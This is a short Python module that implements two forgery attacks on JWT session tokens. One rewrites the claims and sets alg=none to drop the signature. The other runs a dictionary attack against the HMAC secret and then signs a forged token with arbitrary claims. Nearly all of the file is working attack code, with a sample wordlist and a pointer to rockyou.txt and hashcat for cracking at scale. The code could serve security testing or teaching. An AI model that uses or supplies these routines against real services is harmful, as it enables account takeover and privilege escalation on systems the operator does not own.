"""
Two forgery attacks on JWT session tokens.

  forge_alg_none  -- rewrite the claims, set alg=none, drop the signature.
                     Works against any server that trusts the alg header.
  crack_secret    -- dictionary-attack the HMAC secret offline, then mint a
                     perfectly-signed token with whatever claims you like.

Both take a legitimately-issued token as the starting point, which is all an
attacker who has logged in once actually has.
"""

from __future__ import annotations

import jwt_lib

# A tiny password list. In practice this is rockyou.txt or a JWT-secret
# wordlist run through hashcat mode 16500 at millions of guesses/sec.
WORDLIST = [
    "password", "123456", "admin", "changeme", "jwt",
    "secret", "s3cr3t", "letmein", "privasi", "qwerty",
]


def forge_alg_none(token: str, **claim_overrides) -> str:
    """Take a token, change claims, and strip it to an unsigned alg:none token."""
    _, payload, _ = jwt_lib.decode_unverified(token)
    payload.update(claim_overrides)
    return jwt_lib.encode(payload, secret=b"", alg="none")


def crack_secret(token: str, wordlist=WORDLIST) -> bytes | None:
    """Recover the HMAC secret by re-signing the token with each candidate."""
    header_b64, payload_b64, sig = token.split(".")
    signing_input = f"{header_b64}.{payload_b64}".encode()
    for candidate in wordlist:
        if jwt_lib._sign_hs256(signing_input, candidate.encode()) == sig:
            return candidate.encode()
    return None


def forge_with_secret(token: str, secret: bytes, **claim_overrides) -> str:
    """Once the secret is known, forge a valid HS256 token with new claims."""
    _, payload, _ = jwt_lib.decode_unverified(token)
    payload.update(claim_overrides)
    return jwt_lib.encode(payload, secret=secret, alg="HS256")
